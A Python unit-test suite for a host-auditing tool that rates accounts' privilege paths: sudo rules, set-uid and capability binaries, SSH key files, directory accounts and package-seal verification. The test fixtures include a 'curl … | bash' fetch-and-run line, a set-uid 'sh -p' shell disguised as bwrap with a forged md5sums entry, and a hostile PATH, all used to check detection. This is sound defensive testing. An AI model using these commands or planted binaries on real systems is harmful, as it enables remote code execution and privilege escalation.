        # find no es de los hechos para ser set-uid: escape aunque su paquete lo liste y nada esté sellado aún
        # (la CI de eee9e493: con el findutils.md5sums del runner, salía «sin comprobar»)
        from arx.modules import pkgdb
        with mock.patch.object(pkgdb, "backend", lambda: "dpkg"), \
                mock.patch.object(users, "_md5sums_of", lambda name: ["/x.md5sums"]), \
                mock.patch.object(users, "_md5_line", lambda md5file, path: "0" * 32):
            self.assertIs(users.packaged_setuid("/usr/bin/find", "findutils"), False)

    def test_cap_setuid_on_vim_is_critical(self):
        self.write("usr/bin/vim.basic", "", 0o755)
        alice = self.inv(caps={"/usr/bin/vim.basic": "cap_setuid"}, escapes=lambda path: "vim" in path)["alice"]
        self.assertEqual((alice["level"], alice["paths"][0]["code"]), (4, "caps_root"))

    def test_more_sensitive_paths(self):
        self.write("etc/sudo.conf", "Plugin sudoers_policy sudoers.so\n")
        os.makedirs(os.path.join(self.root, "etc/sysctl.d"), exist_ok=True)
        for i in range(3000):
            self.write(f"usr/sbin/t{i}", "", 0o755)
        self.write("usr/local/sbin/last-of-all", "", 0o755)
        paths = [p for p, _st in users.sensitive_entries(self.root)]
        self.assertIn("/etc/sudo.conf", paths)
        self.assertIn("/etc/sysctl.d", paths)
        self.assertIn("/usr/local/sbin/last-of-all", paths)   # todas, también después de miles

    # M4 · AuthorizedKeysCommand
    def test_authorized_keys_command_lets_it_in_without_a_key_file(self):
        self.write("etc/ssh/sshd_config", "AuthorizedKeysCommand /usr/bin/ec2-instance-connect %u\n"
                                          "AuthorizedKeysCommandUser nobody\n")
        inv = self.inv()
        self.assertEqual((inv["deploy"]["level"], inv["locked"]["level"]), (4, 2))
        self.assertIn("login_key_command", [p["code"] for p in inv["locked"]["paths"]])
        self.assertEqual(inv["daemon"]["level"], 0)   # sin shell de entrada, no

    # M5 · las cuentas de NSS
    def test_directory_accounts_are_listed_and_seen_ones_added(self):
        def getent(keys, budget):
            rows = {"ana.ldap": ["ana.ldap", "*", "50001", "50001", "", "/home/ana.ldap", "/bin/bash"],
                    "luis.ldap": ["luis.ldap", "*", "50002", "50002", "", "/home/luis.ldap", "/bin/bash"]}
            if not keys:
                return [["alice", "x", "1004", "1004", "", "/home/alice", "/bin/bash"], rows["ana.ldap"]]
            return [rows[k] for k in keys if k in rows]
        extra = users.nss_accounts({"alice"}, extra_names=["luis.ldap", "nadie"], getent=getent)
        self.assertEqual([(a["name"], a["source"], a["pw"], a["seen"]) for a in extra],
                         [("ana.ldap", "nss", "directory", False), ("luis.ldap", "nss", "directory", True)])
        a = self.inv(accounts=[*users.read_passwd(self.root), extra[1]])["luis.ldap"]
        self.assertEqual((a["level"], a["paths"][0]["code"]), (2, "login_password"))

    # bajos
    def test_kvm_is_medium_and_microk8s_critical(self):
        self.write("etc/group", "kvm:x:998:locked\nmicrok8s:x:997:daemon\n")
        inv = self.inv()
        self.assertEqual((inv["locked"]["level"], inv["locked"]["paths"][0]["code"]), (2, "group_kvm"))
        self.assertIn("no da los del administrador", inv["locked"]["because"])
        self.assertEqual(inv["daemon"]["level"], 4)

    def test_sudo_as_a_powerful_group_or_as_a_critical_account(self):
        self.add(("hugo", 1106, "/bin/bash"), ("iris", 1107, "/bin/bash"))
        SUDO.update({"hugo": "User hugo may run the following commands on host:\n    (: docker) ALL\n",
                     "iris": "User iris may run the following commands on host:\n    (deploy) /usr/bin/id\n"})
        self.addCleanup(lambda: [SUDO.pop(n, None) for n in ("hugo", "iris")])
        self.write("etc/sudoers.d/94-as", "hugo ALL=(:docker) ALL\niris ALL=(deploy) /usr/bin/id\n")
        inv = self.inv()
        self.assertEqual((inv["hugo"]["level"], inv["hugo"]["paths"][0]["code"]), (4, "sudo_as_group"))
        self.assertEqual((inv["iris"]["level"], inv["iris"]["paths"][0]["code"]), (4, "sudo_as_user"))
        self.assertIn("deploy", inv["iris"]["because"])

    def test_writing_the_home_of_a_critical_account(self):
        self.add_writer()
        os.makedirs(os.path.join(self.root, "home/deploy/.ssh"), exist_ok=True)   # de quien corre la suite = writer
        w = self.inv()["writer"]
        p = next(p for p in w["paths"] if p["code"] == "account_home")
        self.assertEqual((p["level"], p["evidence"]["user"]), (4, "deploy"))

    def test_passwords_in_a_sudo_rule_are_hidden_and_never_reach_the_ai(self):
        self.add(("dba", 1108, "/bin/bash"))
        SUDO["dba"] = "User dba may run the following commands on host:\n    (root) /usr/bin/mysql -pSuperSecreto1 db\n"
        self.addCleanup(SUDO.pop, "dba", None)
        self.write("etc/sudoers.d/95-dba", "dba ALL=(root) /usr/bin/mysql -pSuperSecreto1 db\n")
        ctx = self.ctx()
        dba = {a["name"]: a for a in users.inventory(ctx, note=False)}["dba"]
        self.assertNotIn("SuperSecreto1", json.dumps(dba))
        eng = FakeEngine({"summary": "x", "timeline": [], "does_not_fit": [], "recommendation": "y",
                          "evidence_used": []})
        users.explain_ai(dba, ctx, cfg={"providers": {"fake": "m"}}, eng=eng)
        self.assertNotIn("SuperSecreto1", eng.messages[0]["content"])

    def test_the_guard_tries_again_if_the_check_failed(self):
        users._acct.update(users._ACCT0)
        self.addCleanup(lambda: users._acct.update(users._ACCT0))
        calls = []

        def broken():
            calls.append(1)
            raise RuntimeError("boom")
        with mock.patch.object(users, "_signature", lambda root="": ("same",)):
            with self.assertRaises(RuntimeError):
                users.account_findings(ctx_factory=broken, now=NOW)
            with self.assertRaises(RuntimeError):
                users.account_findings(ctx_factory=broken, now=NOW)
        self.assertEqual(len(calls), 2)   # la firma no se guardó: se vuelve a mirar


class AccountFiles(Tree):
    """X1 (rev-013-f1b): lo que una cuenta controla se lee como root sin darle nada que ella no podría leer: sin
    seguir sus enlaces, solo un fichero regular suyo o de root, y sin abrir nunca un FIFO o un dispositivo."""

    def keys_of(self, **over):
        return self.inv(**over)["bob"]["access"]["keys"]

    def test_a_link_to_someone_elses_key_file_is_not_followed(self):
        other_line, other_fp = key_line(b"root-key")
        self.write("root/.ssh/authorized_keys", other_line + "\n", 0o600)
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        os.remove(path)
        os.symlink(os.path.join(self.root, "root/.ssh/authorized_keys"), path)
        self.assertEqual(self.keys_of(), [])
        self.assertNotIn(other_fp, json.dumps(self.inv()["bob"]))

    def test_a_linked_ssh_folder_is_not_followed(self):
        other_line, _fp = key_line(b"elsewhere")
        self.write("srv/keys/authorized_keys", other_line + "\n")
        shutil.rmtree(os.path.join(self.root, "home/bob/.ssh"))
        os.symlink(os.path.join(self.root, "srv/keys"), os.path.join(self.root, "home/bob/.ssh"))
        self.assertEqual(self.keys_of(), [])

    def test_a_fifo_or_a_device_in_its_place_never_hangs_nor_is_opened(self):
        """Un FIFO hace de /dev/watchdog: abrirlo de verdad lo «armaría». Ni se abre ni cuelga."""
        import threading
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        os.remove(path)
        os.mkfifo(path)
        writer_opened = threading.Event()

        def writer():   # si alguien abriera el FIFO para leer, este open volvería
            try:
                fd = os.open(path, os.O_WRONLY)
                writer_opened.set()
                os.close(fd)
            except OSError:
                pass
        t = threading.Thread(target=writer, daemon=True)
        t.start()
        out = []
        reader = threading.Thread(target=lambda: out.append(self.keys_of()), daemon=True)
        reader.start()
        reader.join(10)
        self.assertFalse(reader.is_alive(), "se colgó en el FIFO")
        self.assertEqual(out, [[]])
        self.assertFalse(writer_opened.wait(0.3), "el FIFO se abrió")
        fd = os.open(path, os.O_RDONLY | os.O_NONBLOCK)   # soltar al escritor
        os.close(fd)
        os.symlink(path, os.path.join(self.root, "home/bob/.ssh/authorized_keys2"))   # un enlace a él, tampoco
        self.assertEqual(self.keys_of(), [])

    def test_a_key_file_of_another_account_is_ignored(self):
        strict = (lambda st, acc: st.st_uid in (acc["uid"], 0))   # lo que vale en un servidor: suyo o de root
        self.assertEqual(self.keys_of(owner_ok=strict), [])        # el árbol es de quien corre la suite, no de bob
        self.assertEqual(len(self.keys_of()), 1)

    def test_a_huge_key_file_is_read_whole_and_said(self):
        line, fp = key_line(b"last")
        self.write("home/bob/.ssh/authorized_keys", ("# relleno\n" * 150000) + line + "\n")
        bob = self.inv()["bob"]
        self.assertEqual([k["fingerprint"] for k in bob["access"]["keys"]], [fp])   # la del final, también
        self.assertIn("keys_file_large", [s["code"] for s in bob["signals"]])

    def test_the_report_never_opens_a_fifo_to_hash_it(self):
        from arx.modules import report
        fifo = os.path.join(self.root, "fifo")
        os.mkfifo(fifo)
        self.assertIsNone(report._sha256(fifo))


class Rev013f1c(Tree):
    """La comprobación rev-013-f1c: Y1 (authorized_keys con memoria constante), Y2 (llaves detrás de un enlace), Y4
    (ningún sudo vivo al vencer el presupuesto) y Y5 (los ficheros de root grandes, línea a línea)."""

    def peak(self, fn):
        import tracemalloc
        tracemalloc.start()
        try:
            out = fn()
            return out, tracemalloc.get_traced_memory()[1]
        finally:
            tracemalloc.stop()

    def test_y1_a_key_file_without_line_breaks_costs_constant_memory(self):
        """256 MiB sin un salto (un fichero disperso: no ocupa disco) y después una llave: se lee entero, la llave
        cuenta, la línea enorme se salta (sshd tampoco la tomaría) y la memoria no crece con el fichero."""
        line, fp = key_line(b"tras-el-relleno")
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        with open(path, "wb") as f:
            f.truncate(256 << 20)
            f.seek(256 << 20)
            f.write(("\n" + line + "\n").encode())
        acc = {"name": "bob", "uid": 1005, "gid": 1005, "home": "/home/bob", "shell": "/bin/bash"}
        files: list = []
        keys, peak = self.peak(lambda: users.authorized_keys(acc, {}, self.root, files=files))
        self.assertEqual([k["fingerprint"] for k in keys], [fp])
        self.assertLess(peak, 4 << 20, f"pico de {peak >> 20} MiB")
        self.assertEqual(files[0]["size"], (256 << 20) + len(line) + 2)          # el tamaño, por fstat
        bob = self.inv()["bob"]
        self.assertIn("keys_file_large", [g["code"] for g in bob["signals"]])

    def test_y1_an_overlong_line_is_skipped_and_the_next_one_counts(self):
        line, fp = key_line(b"siguiente")
        big = "ssh-ed25519 " + "A" * (users.SSHD_MAX_LINE + 10) + " largo"
        self.write("home/bob/.ssh/authorized_keys", big + "\n" + line + "\n")
        self.assertEqual([k["fingerprint"] for k in self.inv()["bob"]["access"]["keys"]], [fp])

    def test_y2_a_link_inside_its_own_home_counts_as_a_key_and_is_said(self):
        line, fp = key_line(b"escondida")
        self.write("home/bob/.cache/k", line + "\n")
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        os.remove(path)
        os.symlink("../.cache/k", path)
        bob = self.inv()["bob"]
        self.assertEqual([k["fingerprint"] for k in bob["access"]["keys"]], [fp])
        self.assertIn("login_key", [p["code"] for p in bob["paths"]])
        self.assertIn("keys_linked", [g["code"] for g in bob["signals"]])
        os.remove(path)
        os.symlink("/home/bob/.cache/k", path)                       # absoluto: el mismo sitio en este servidor
        self.assertEqual([k["fingerprint"] for k in self.inv()["bob"]["access"]["keys"]], [fp])

    def test_y2_a_link_elsewhere_is_not_read_but_counts_as_a_way_in(self):
        other, other_fp = key_line(b"de-root")
        self.write("root/.ssh/authorized_keys", other + "\n", 0o600)
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        os.remove(path)
        os.symlink("/root/.ssh/authorized_keys", path)
        bob = self.inv()["bob"]
        self.assertEqual(bob["access"]["keys"], [])
        self.assertNotIn(other_fp, json.dumps(bob))
        self.assertEqual(bob["level"], 2)                             # sshd lo seguiría: puede entrar con llave
        self.assertIn("login_key", [p["code"] for p in bob["paths"]])
        self.assertIn("keys_link_elsewhere", [g["code"] for g in bob["signals"]])
        # dentro de su home pero de otro dueño: tampoco se lee
        self.write("home/bob/.cache/k", other + "\n")
        os.remove(path)
        os.symlink("../.cache/k", path)
        bob = self.inv(own_only=lambda st, acc: False)["bob"]
        self.assertEqual(bob["access"]["keys"], [])
        self.assertIn("keys_link_not_file", [g["code"] for g in bob["signals"]])

    def test_y2_a_link_to_a_fifo_inside_its_home_is_never_opened(self):
        import threading
        fifo = os.path.join(self.root, "home/bob/.cache/w")
        os.makedirs(os.path.dirname(fifo))
        os.mkfifo(fifo)
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        os.remove(path)
        os.symlink("../.cache/w", path)
        opened = threading.Event()

        def writer():
            try:
                fd = os.open(fifo, os.O_WRONLY)
                opened.set()
                os.close(fd)
            except OSError:
                pass
        threading.Thread(target=writer, daemon=True).start()
        out = []
        t = threading.Thread(target=lambda: out.append(self.inv()["bob"]), daemon=True)
        t.start()
        t.join(10)
        self.assertFalse(t.is_alive(), "se colgó")
        self.assertFalse(opened.wait(0.3), "el FIFO se abrió")
        self.assertIn("keys_link_not_file", [g["code"] for g in out[0]["signals"]])   # dentro de su carpeta: su texto
        os.close(os.open(fifo, os.O_RDONLY | os.O_NONBLOCK))

    def test_y4_no_sudo_is_left_alive_after_the_inventory(self):
        sleep = shutil.which("sleep", path="/usr/bin:/bin")
        if not sleep:
            self.skipTest("sin sleep")
        started = []

        def ask(name):   # como sudo_list dentro del inventario: por el registro del hilo
            kids = users._tls.kids
            got = kids.run([sleep, "30"], {"PATH": "/usr/bin:/bin"}, 30)
            started.append(name)
            return got
        accounts = [{"name": f"u{i}", "uid": 2000 + i, "gid": 2000 + i, "home": "/", "shell": "/bin/sh"}
                    for i in range(6)]
        ctx = {"has_sudo": True, "sudo_scope": None, "sudo": ask, "group_index": {"members": {}, "by_gid": {}},
               "groups": {}, "live": True}
        before = set(self._sleeps(sleep))
        t = time.monotonic()
        with mock.patch.object(users, "SUDO_BUDGET_S", 0.5):
            got = users.resolve_sudo(ctx, accounts)
        self.assertLess(time.monotonic() - t, 8)
        self.assertEqual(set(got.values()), {None})
        self.assertEqual(set(self._sleeps(sleep)) - before, set(), "quedaron procesos vivos")

    @staticmethod
    def _sleeps(sleep):
        import subprocess
        r = subprocess.run(["ps", "-axo", "pid=,ppid=,command="], capture_output=True, text=True, timeout=10)
        me = str(os.getpid())
        return [ln.split()[0] for ln in r.stdout.splitlines()
                if ln.split()[1:2] == [me] and f"{sleep} 30" in ln]

    def test_y5_big_root_files_are_read_line_by_line(self):
        rules = "alice ALL=(ALL) ALL\n" * 600000                     # unos 11 MiB
        self.write("etc/sudoers.d/90-big", rules)
        scope, peak = self.peak(lambda: users.sudo_scope(self.root))
        self.assertIn("alice", scope["users"])
        self.assertLess(peak, 4 << 20, f"pico de {peak >> 20} MiB")
        many = "".join(f"u{i}:x:{3000 + i}:{3000 + i}::/home/u{i}:/bin/sh\n" for i in range(200000))
        self.write("etc/passwd", many)
        accounts, peak = self.peak(lambda: len(users.read_passwd(self.root)))
        self.assertEqual(accounts, 200000)
        self.assertEqual(users.sudoers_files(self.root), ["/etc/sudoers", "/etc/sudoers.d/90-big"])

    def test_y5_continued_lines_and_includes_still_parse(self):
        self.write("etc/sudoers.d/91-cont", "carol, \\\n  dave ALL=(root) /usr/bin/systemctl\n")
        scope = users.sudo_scope(self.root)
        self.assertTrue({"carol", "dave"} <= scope["users"])


class Rev013f1d(Tree):
    """rev-013-f1d: Z2 (los huecos de un authorized_keys disperso no se leen) y Z3 (una línea enorme de un fichero de
    root se descarta sin juntarla; un FUSE en el camino de un enlace no se toca)."""

    def test_z2_a_sparse_key_file_of_64_gib_is_quick(self):
        line, fp = key_line(b"tras-64-gib")
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        with open(path, "wb") as f:
            f.write(b"# al principio\n")
            f.truncate(64 << 30)
            f.seek(64 << 30)
            f.write(("\n" + line + "\n").encode())
        acc = {"name": "bob", "uid": 1005, "gid": 1005, "home": "/home/bob", "shell": "/bin/bash"}
        t = time.monotonic()
        keys = users.authorized_keys(acc, {}, self.root)
        took = time.monotonic() - t
        self.assertEqual([k["fingerprint"] for k in keys], [fp])
        if hasattr(os, "SEEK_DATA"):
            self.assertLess(took, 5, f"{took:.1f} s")

    def test_z2_a_hole_inside_a_key_line_spoils_only_that_line(self):
        line, fp = key_line(b"buena")
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        with open(path, "wb") as f:
            f.write(b"ssh-ed25519 AAAA")             # una línea que sigue en el hueco: no es una llave
            f.truncate(8 << 20)
            f.seek(8 << 20)
            f.write(("\n" + line + "\n").encode())
        acc = {"name": "bob", "uid": 1005, "gid": 1005, "home": "/home/bob", "shell": "/bin/bash"}
        self.assertEqual([k["fingerprint"] for k in users.authorized_keys(acc, {}, self.root)], [fp])

    def test_z3_a_huge_line_in_a_root_file_is_dropped_without_gathering_it(self):
        import tracemalloc
        with open(os.path.join(self.root, "etc/passwd"), "a") as f:
            f.write("x" * (24 << 20) + "\n")
            f.write("late:x:1500:1500::/home/late:/bin/bash\n")
        tracemalloc.start()
        try:
            names = [a["name"] for a in users.read_passwd(self.root)]
            peak = tracemalloc.get_traced_memory()[1]
        finally:
            tracemalloc.stop()
        self.assertIn("late", names)
        self.assertLess(peak, 20 << 20, f"pico de {peak >> 20} MiB")
        ctx = self.ctx()
        self.assertTrue(any("/etc/passwd" in n and "MiB" in n for n in ctx["notes"]), ctx["notes"])

    def test_z3_a_link_through_a_fuse_mount_is_not_touched(self):
        from arx.modules import fusefence
        line, _fp = key_line(b"en-fuse")
        self.write("home/bob/.cache/k", line + "\n")
        path = os.path.join(self.root, "home/bob/.ssh/authorized_keys")
        os.remove(path)
        os.symlink("../.cache/k", path)
        touched = []
        real_lstat = users._lstat

        def lstat(p):
            touched.append(p)
            return real_lstat(p)
        with mock.patch.object(fusefence, "risky", lambda p: {"point": "/home/bob/.cache"} if p.startswith(
                "/home/bob/.cache") else None), mock.patch.object(users, "_lstat", lstat):
            real, target = users._link_target(self.root, "/home/bob/.ssh/authorized_keys",
                                              {"name": "bob", "uid": 1005, "home": "/home/bob"})
        self.assertIsNone(real)
        self.assertFalse([p for p in touched if "/.cache" in p], touched)


class Minor(Tree):
    """Los bajos de rev-013-f1b."""

    def test_a_redirection_in_cron_is_not_code(self):
        self.assertEqual(users.cron_command_paths("/opt/app/backup.sh --all > /var/log/app/backup.log 2>&1"),
                         ["/opt/app/backup.sh"])
        self.assertEqual(users.cron_command_paths("PATH=/x cd /srv && /usr/bin/python3 /srv/job.py </etc/in >>/tmp/o"),
                         ["/srv", "/usr/bin/python3", "/srv/job.py"])
        self.assertEqual(users.cron_command_paths("curl -s http://198.51.100.7/x.sh | bash"), [])

    def test_sudo_is_run_by_its_absolute_path_with_a_minimal_environment(self):
        seen = {}

        def run(argv, **k):
            seen.update(argv=argv, env=k.get("env"))
            return type("R", (), {"stdout": "User x may run the following commands on h:\n", "stderr": "",
                                  "returncode": 0})()
        with mock.patch.object(users, "_tool", lambda name: "/usr/bin/sudo"), \
                mock.patch("arx.runcmd.run", run), mock.patch.dict(os.environ, {"PATH": "/evil:/usr/bin", "X": "1"}):
            users.sudo_list("alice")
        self.assertEqual(seen["argv"][:2], ["/usr/bin/sudo", "-n"])
        self.assertEqual(seen["env"], {"LC_ALL": "C", "PATH": "/usr/sbin:/usr/bin:/sbin:/bin"})
        self.assertIsNone(users.sudo_list("-x"))

    def test_a_slow_directory_does_not_hold_the_inventory(self):
        def getent(keys, budget):
            if not keys:   # enumerar: el directorio tarda y solo llega una parte (la corta _getent; ver abajo)
                return [["ana", "*", "50001", "50001", "", "/home/ana", "/bin/bash"]]
            return [["luis", "*", "50002", "50002", "", "/home/luis", "/bin/bash"]]
        got = users.nss_accounts({"root"}, extra_names=["luis"], getent=getent)
        self.assertEqual([(a["name"], a["seen"]) for a in got], [("ana", False), ("luis", True)])
        t = time.monotonic()
        out = users.bounded_map(lambda x: time.sleep(30) if x == "slow" else x, ["a", "slow", "b"], 0.5, workers=2)
        self.assertLess(time.monotonic() - t, 2.0)
        self.assertEqual(out, {"a": "a", "b": "b"})

    def test_the_real_getent_is_cut_by_the_clock(self):
        import subprocess
        with mock.patch.object(users, "_tool", lambda name: "/usr/bin/getent"), \
                mock.patch("arx.runcmd.run", side_effect=subprocess.TimeoutExpired(
                    ["getent"], 1, output=b"ana:*:50001:50001::/home/ana:/bin/bash\npart")):
            self.assertEqual(users._getent([], 1.0), [["ana", "*", "50001", "50001", "", "/home/ana", "/bin/bash"]])

    def test_an_unseen_directory_account_home_is_not_touched(self):
        acc = {"name": "ana", "uid": 50001, "gid": 50001, "home": "/home/bob", "shell": "/bin/bash",
               "pw": "directory", "source": "nss", "seen": False}
        a = self.inv(accounts=[*users.read_passwd(self.root), acc])["ana"]
        self.assertEqual(a["access"]["keys"], [])   # el home de bob tiene llaves, pero no se mira

    def test_setuid_helpers_by_design_are_not_escapes(self):
        """Y3 (rev-013-f1c): se exime el fichero que su paquete instala en esa ruta, verificado por su huella; ni un
        nombre de la lista ni un dueño «?» (dpkg no contestó) bastan."""
        files = {rel: self.write(rel, "", 0o4755) for rel in ("usr/bin/bwrap", "usr/bin/firejail", "usr/bin/find",
                                                               "usr/local/bin/bwrap", "usr/bin/helper")}
        owners = {"/usr/bin/bwrap": "bubblewrap", "/usr/bin/firejail": "firejail", "/usr/bin/find": "findutils",
                  "/usr/local/bin/bwrap": "?", "/usr/bin/helper": "?"}
        suid = [(f"/{rel}", os.lstat(p), owners[f"/{rel}"]) for rel, p in files.items()]
        verified = {"/usr/bin/bwrap", "/usr/bin/firejail", "/usr/bin/helper"}   # helper: su huella cuadra, su dueño no se supo
        seen = []

        def by_design(path, pkg):
            seen.append((path, pkg))
            return pkg != "?" and path in verified
        inv = self.inv(suid=suid, escapes=lambda path: True, packaged_setuid=by_design)
        flagged = sorted(p["evidence"]["path"] for p in inv["alice"]["paths"] if p["code"] == "suid_escape")
        self.assertEqual(flagged, ["/usr/bin/find", "/usr/bin/helper", "/usr/local/bin/bwrap"])

    origin: dict = {}
    extra_status: dict = {}

    def sealed_host(self, sealed):
        """Un dpkg de mentira (su carpeta info) con bubblewrap, y lo que pkgseal dice de cada .md5sums (y de su
        origen: «signed» si no se dice otra cosa)."""
        import hashlib
        from arx.modules import aptchain, pkgdb, pkgseal
        info = os.path.join(self.d, "dpkg-info")
        os.makedirs(info, exist_ok=True)
        bwrap = self.write("usr/bin/bwrap", "bubblewrap de verdad", 0o4755)
        with open(os.path.join(info, "bubblewrap.md5sums"), "w") as f:
            f.write(f"{hashlib.md5(b'bubblewrap de verdad').hexdigest()}  {bwrap.lstrip('/')}\n")
        sums = os.path.join(info, "bubblewrap.md5sums")
        # dpkg lo tiene instalado (su status) y pkgseal, en su registro, con el .md5sums de ahora (salvo `sealed` vacío:
        # nada sellado todavía)
        status = {"name": "bubblewrap", "arch": "arm64", "version": "0.11.0-2", "conffiles": {}}
        with open(sums, "rb") as fh:
            rec = {"ver": "0.11.0-2", "md5": pkgseal._digest(fh.read()), "lvl": "signed", "signer": DEB}
        store = {"pkgs": {"bubblewrap:arm64": rec}} if sealed else {}
        for obj, name, value in ((aptchain, "DPKG_INFO", info), (pkgdb, "backend", lambda: "dpkg"),
                                 (pkgseal, "manifest_ok", lambda pkg, path=None: sealed.get(pkg)),
                                 (pkgseal, "origin", lambda pkg: self.origin.get(pkg, "signed")),
                                 (pkgseal, "_status_for", lambda pkg: dict(status) if pkg.startswith("bubblewrap")
                                  else self.extra_status.get(pkg)),
                                 (pkgseal, "load", lambda: store)):
            p = mock.patch.object(obj, name, value)
            p.start()
            self.addCleanup(p.stop)
        users._claims_memo.clear()
        self.store, self.status = store, status
        return bwrap, info

    def test_with_dpkg_silent_the_sealed_reference_decides(self):
        """dpkg-query colgado («?»): el dueño sale de los .md5sums que reclaman la ruta y solo vale el sellado."""
        bwrap, info = self.sealed_host({"bubblewrap": True})
        self.assertIs(users.packaged_setuid(bwrap, "?"), True)                 # el legítimo: no es un escape
        fake = self.write("usr/local/bin/bwrap", "una copia de bash", 0o4755)
        self.assertIs(users.packaged_setuid(fake, "?"), False)                 # nadie lo reclama: escape
        with open(bwrap, "w") as f:
            f.write("una copia de bash")
        users._claims_memo.clear()
        self.assertIs(users.packaged_setuid(bwrap, "?"), False)                # la ruta sí, la huella no: escape

    def test_a_hand_edited_md5sums_whitens_nothing(self):
        import hashlib
        _bwrap, info = self.sealed_host({"bubblewrap": False})                # pkgseal: no es el .md5sums sellado
        fake = self.write("usr/local/bin/bwrap", "una copia de bash", 0o4755)
        with open(os.path.join(info, "bubblewrap.md5sums"), "a") as f:
            f.write(f"{hashlib.md5(b'una copia de bash').hexdigest()}  {fake.lstrip('/')}\n")
        users._claims_memo.clear()
        self.assertIs(users.packaged_setuid(fake, "bubblewrap"), False)        # con dpkg contestando
        self.assertIs(users.packaged_setuid(fake, "?"), False)                 # y sin él

    def test_z1_a_line_added_by_hand_to_the_md5sums_does_not_whiten_a_foreign_setuid(self):
        """La prueba del revisor (rev-013-f1d, Z1): un sh -p set-uid como /usr/local/bin/bwrap, apuntado como de
        bubblewrap y con su línea en bubblewrap.md5sums. Con lo sellado, ese .md5sums ya no es el sellado: escape,
        nivel 4. Sin nada sellado aún, no se exime: queda sin comprobar (una nota)."""
        import hashlib
        _bwrap, info = self.sealed_host({"bubblewrap": False})
        fake = self.write("usr/local/bin/bwrap", "#!/bin/sh -p", 0o4755)
        with open(os.path.join(info, "bubblewrap.md5sums"), "a") as f:
            f.write(f"{hashlib.md5(b'#!/bin/sh -p').hexdigest()}  {fake.lstrip('/')}\n")
        suid = [("/usr/local/bin/bwrap", os.lstat(fake), "bubblewrap")]
        real = lambda path, pkg: users.packaged_setuid(self.root + path, pkg)   # noqa: E731 - las rutas del árbol
        bob = self.inv(suid=suid, escapes=lambda path: True, packaged_setuid=real)["bob"]
        self.assertEqual(bob["level"], 4)
        self.assertIn("suid_escape", [p["code"] for p in bob["paths"]])
        self.sealed_host({})                                                   # nada sellado todavía
        with open(os.path.join(info, "bubblewrap.md5sums"), "a") as f:
            f.write(f"{hashlib.md5(b'#!/bin/sh -p').hexdigest()}  {fake.lstrip('/')}\n")
        self.assertIsNone(users.packaged_setuid(fake, "bubblewrap"))

    def test_a_shell_copied_under_a_helper_name_is_forged_even_if_it_does_not_seem_to_escape(self):
        """El laboratorio: sh -p copiado como /usr/local/bin/bwrap, por su nombre, no parece dejar actuar (execcaps mira
        el de bwrap). Un ayudante con nombre de los hechos para ser set-uid se comprueba siempre: no es el fichero de
        su paquete → suid_forged, nivel 4."""
        import hashlib
        _bwrap, info = self.sealed_host({"bubblewrap": False})
        fake = self.write("usr/local/bin/bwrap", "#!/bin/sh -p", 0o4755)
        with open(os.path.join(info, "bubblewrap.md5sums"), "a") as f:
            f.write(f"{hashlib.md5(b'#!/bin/sh -p').hexdigest()}  {fake.lstrip('/')}\n")
        suid = [("/usr/local/bin/bwrap", os.lstat(fake), "bubblewrap")]
        real = lambda path, pkg: users.packaged_setuid(self.root + path, pkg)   # noqa: E731
        bob = self.inv(suid=suid, escapes=lambda path: False, packaged_setuid=real)["bob"]
        self.assertEqual(bob["level"], 4)
        self.assertIn("suid_forged", [p["code"] for p in bob["paths"]])
        # un set-uid de paquete que ni es un ayudante ni deja actuar: como antes, nada
        other = self.write("usr/bin/lsx", "x", 0o4755)
        bob = self.inv(suid=[("/usr/bin/lsx", os.lstat(other), "coreutils")], escapes=lambda path: False,
                       packaged_setuid=real)["bob"]
        self.assertEqual(bob["level"], 2)

    def test_z1_rpm_needs_the_header_signature_checked(self):
        from arx.modules import pkgdb, rpmdb, rpmtrust
        path = self.write("usr/bin/su", "su de verdad", 0o4755)

        class F:
            def __init__(self):
                self.path, self.mode, self.digest = path, stat.S_IFREG | stat.S_ISUID | 0o755, "d"

        class H:
            def files(self):
                return [F()]

            def digest_algo(self):
                return "sha256"

        class Db:
            def headers_listing(self, p):
                return [H()]
        for obj, name, value in ((pkgdb, "backend", lambda: "rpm"), (rpmdb, "db", lambda: Db()),
                                 (rpmdb, "_digest", lambda p, algo: "d")):
            patch = mock.patch.object(obj, name, value)
            patch.start()
            self.addCleanup(patch.stop)
        from types import SimpleNamespace
        from arx.modules import pkgseal
        red_hat = SimpleNamespace(primary="567E347AD0044ADE55BA8A5F199E2F91FD431D51")   # release key 2
        with mock.patch.object(archivekeys, "host_distro", lambda root="": "rhel"), \
                mock.patch.object(pkgseal, "load", lambda: {}):
            with mock.patch.object(rpmtrust, "header_verified", lambda h: None):
                self.assertIsNone(users.packaged_setuid(path, "util-linux"))   # sin la firma comprobada: no prueba
            with mock.patch.object(rpmtrust, "header_verified", lambda h: red_hat):
                self.assertIs(users.packaged_setuid(path, "util-linux"), True)
            # U2: firmada y entera, pero por una llave que no es de la distribución (fijada, de un tercero): sin comprobar
            with mock.patch.object(rpmtrust, "header_verified", lambda h: SimpleNamespace(primary="AB" * 20)):
                self.assertIsNone(users.packaged_setuid(path, "util-linux"))
                self.assertEqual(users.UNCHECKED_WHY[path], "thirdparty")

    def test_a_first_use_seal_not_yet_verified_is_not_enough(self):
        """Sellado al primer uso («tofu»), sin verificar aún contra la firma: un .md5sums editado antes de instalar Arx
        se sellaría así. No exime: sin comprobar (arx report lo juzga al momento contra el repositorio firmado)."""
        bwrap, _info = self.sealed_host({"bubblewrap": True})
        self.store["pkgs"]["bubblewrap:arm64"]["lvl"] = "tofu"
        self.origin = {"bubblewrap": None}
        self.assertIsNone(users.packaged_setuid(bwrap, "bubblewrap"))
        self.assertEqual(users.UNCHECKED_WHY[bwrap], "unverified")
        self.origin = {"bubblewrap": "local"}
        self.assertIsNone(users.packaged_setuid(bwrap, "bubblewrap"))

    def test_a_package_that_lists_the_path_as_it_was_before_the_merged_usr(self):
        """Ubuntu 24.04: fuse3 lista «bin/fusermount3» y el fichero es /usr/bin/fusermount3."""
        from arx.modules import pkgdb
        self.assertEqual(users._listed_as("/usr/bin/fusermount3", "fuse3"), ["usr/bin/fusermount3", "bin/fusermount3"])
